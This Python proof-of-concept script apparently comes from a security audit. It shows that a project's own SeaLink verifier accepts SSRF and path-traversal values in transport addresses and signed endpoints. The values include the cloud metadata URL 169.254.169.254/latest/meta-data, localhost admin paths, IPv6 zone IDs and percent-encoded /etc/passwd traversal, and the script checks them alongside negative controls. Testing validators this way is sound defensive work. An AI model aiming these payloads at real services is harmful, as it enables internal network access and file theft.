#!/usr/bin/env python3
"""
PoC for H-S1-02 (Class I — Confirmed Spec + Implementation Exploit, HIGH):
SSRF & IPv6 Zone-ID Bypass in Card.transports[].address and TransportBindingSubject.endpoint
via SPEC-01 §7 Step 9b.2 Branches (4)/(5), percent-encoded traversal on ssh:///mls://,
and unconstrained Card.transports[].transport case.

Demonstrates against unmodified tools/seallink_verifier.py with strict Draft 2020-12
JSON Schema validation ENABLED:
  1. Card.transports[].address ACCEPTS bare link-local/ULA IPv6 (`fe80::dead:beef`,
     `fc00::a`, `fd00::1a`), IPv6 zone IDs (`fe80::1%eth0`, `fe80::1%25eth0`), path-suffixed
     private/internal host:port (`localhost:80/admin`, `meta.internal:80/v1`, `foo.local:8080/x`),
     path-suffixed private IPs (`169.254.169.254/latest/meta-data`, `127.0.0.1/admin`),
     trailing-dot internal FQDNs (`localhost.`, `foo.internal.`), single-label internal
     hosts (`metadata`), percent-encoded path traversal (`ssh://example.com/%2e%2e/etc/passwd`,
     `mls://example.com/%2e%2e/x`), and uppercase transport case bypasses (`HTTPS`, `NOSTR`
     carrying `fe80::dead:beef`).
  2. Signed seallink-statement/1 (statement_kind="transport-binding") ACCEPTS the same
     SSRF/zone-ID/traversal payloads in subject.endpoint!
  3. Negative controls: standard private/forbidden forms (`https://127.0.0.1/`,
     `http://127.0.0.1/`, `[::1]:22`, `127.0.0.1:22`, `localhost:5222`, `169.254.169.254:80`,
     `javascript:alert(1)`, `ssh://example.com/../etc/passwd`, `sftp://example.com/%2e%2e/x`)
     ALL refuse WIRE_STRING.
"""

from __future__ import annotations

import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def main() -> None:
    assert sv.jsonschema_available(), "strict Draft 2020-12 jsonschema must be available"
    v_core = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True, enabled_modules={"core"})

    card_base = {
        "contact": "a@example.com",
        "display": "Alice",
        "kind": "person",
        "name": "id/alice",
        "network": "main",
        "relays": [],
        "replaces": 0,
        "role": "dev",
        "seq": 1,
        "transports": [],
        "type": "seallink-card/1",
    }

    # 1. Positive exploit suite on Card.transports[].address (strict Draft 2020-12 schema ON!)
    exploit_card_transports = [
        # Branch 4: bare IPv6 & zone IDs misclassified as opaque <scheme>:<opaque>
        ("custom", "fe80::dead:beef"),
        ("custom", "fc00::a"),
        ("custom", "fd00::1a"),
        ("custom", "fe80::1%eth0"),
        ("custom", "fe80::1%25eth0"),
        # Branch 4: host:port/path misclassified as opaque <scheme>:<opaque>
        ("custom", "localhost:80/admin"),
        ("custom", "meta.internal:80/v1"),
        ("custom", "foo.local:8080/x"),
        # Branch 5: colon-free private IPs with path, trailing-dot internal FQDNs, single-label hosts
        ("custom", "metadata"),
        ("custom", "169.254.169.254/latest/meta-data"),
        ("custom", "127.0.0.1/admin"),
        ("custom", "localhost."),
        ("custom", "foo.internal."),
        # Branch 3: percent-encoded dot-segment traversal on ssh:// and custom authority schemes
        ("ssh", "ssh://example.com/%2e%2e/etc/passwd"),
        ("mls", "mls://example.com/%2e%2e/secret"),
        # Branch 1/2 case bypass: Card.transports[].transport allows uppercase HTTPS / NOSTR
        ("HTTPS", "fe80::dead:beef"),
        ("NOSTR", "fe80::dead:beef"),
    ]
    for tr, addr in exploit_card_transports:
        card = dict(card_base, transports=[{"address": addr, "transport": tr}])
        ok, res = v_core.verify_wire_bytes(sl.jcs_encode(card))
        assert ok, f"expected Card SSRF exploit ({tr!r}, {addr!r}) to pass, got {res}"

    # 2. Positive exploit suite on signed seallink-statement/1 (transport-binding)
    op_sk = sl.deterministic_privkey("h-s1-02-owner")
    role_sk = sl.deterministic_privkey("h-s1-02-role")
    ed_pk = sl.ed25519_pubkey(sl.deterministic_ed25519_seed("h-s1-02-transport-ed"))

    exploit_stmt_endpoints = [
        ("matrix", "fe80::dead:beef"),
        ("matrix", "fe80::1%eth0"),
        ("matrix", "localhost:80/admin"),
        ("matrix", "169.254.169.254/latest/meta-data"),
        ("matrix", "metadata"),
        ("ssh", "ssh://example.com/%2e%2e/etc/passwd"),
        ("mls", "mls://example.com/%2e%2e/secret"),
    ]
    for tr, ep in exploit_stmt_endpoints:
        sp = {
            "genesis": v_core.pinned_genesis,
            "issuer": {
                "name": "id/alice",
                "owner_policy": {"kind": "key", "pk": sl.compressed_pubkey(op_sk)},
                "registration": {"txid": "11" * 32, "vout": 0},
            },
            "network": "main",
            "not_after": 1770086400,
            "not_before": 1770000000,
            "seq": 1,
            "statement_kind": "transport-binding",
            "subject": {"endpoint": ep, "key_alg": "ed25519", "key_hex": ed_pk, "transport": tr},
            "type": "seallink-statement/1",
        }
        env = sl.sign_envelope(sp, [role_sk])
        ok, res = v_core.verify_wire_bytes(sl.jcs_encode(env))
        assert ok, f"expected transport-binding SSRF exploit ({tr!r}, {ep!r}) to pass, got {res}"

    # === NEGATIVE CONTROLS ===
    blocked_cases = [
        ("https", "https://127.0.0.1/"),
        ("https", "http://127.0.0.1/"),
        ("https", "https://[fe80::1]/"),
        ("custom", "[::1]:22"),
        ("custom", "127.0.0.1:22"),
        ("custom", "localhost:5222"),
        ("custom", "169.254.169.254:80"),
        ("custom", "javascript:alert(1)"),
        ("custom", "localhost"),
        ("custom", "169.254.169.254"),
        ("ssh", "ssh://example.com/../etc/passwd"),
        ("custom", "sftp://example.com/%2e%2e/x"),
        ("email", "alice@localhost"),
        ("email", "alice@127.0.0.1"),
    ]
    for tr, addr in blocked_cases:
        card = dict(card_base, transports=[{"address": addr, "transport": tr}])
        ok, code = v_core.verify_wire_bytes(sl.jcs_encode(card))
        assert not ok and code == "WIRE_STRING", f"negative control ({tr!r}, {addr!r}) expected WIRE_STRING, got {(ok, code)}"

    print(
        f"PASS H-S1-02: {len(exploit_card_transports)} Card + {len(exploit_stmt_endpoints)} transport-binding SSRF/zone-ID/traversal bypasses and {len(blocked_cases)} negative controls verified."
    )


if __name__ == "__main__":
    main()
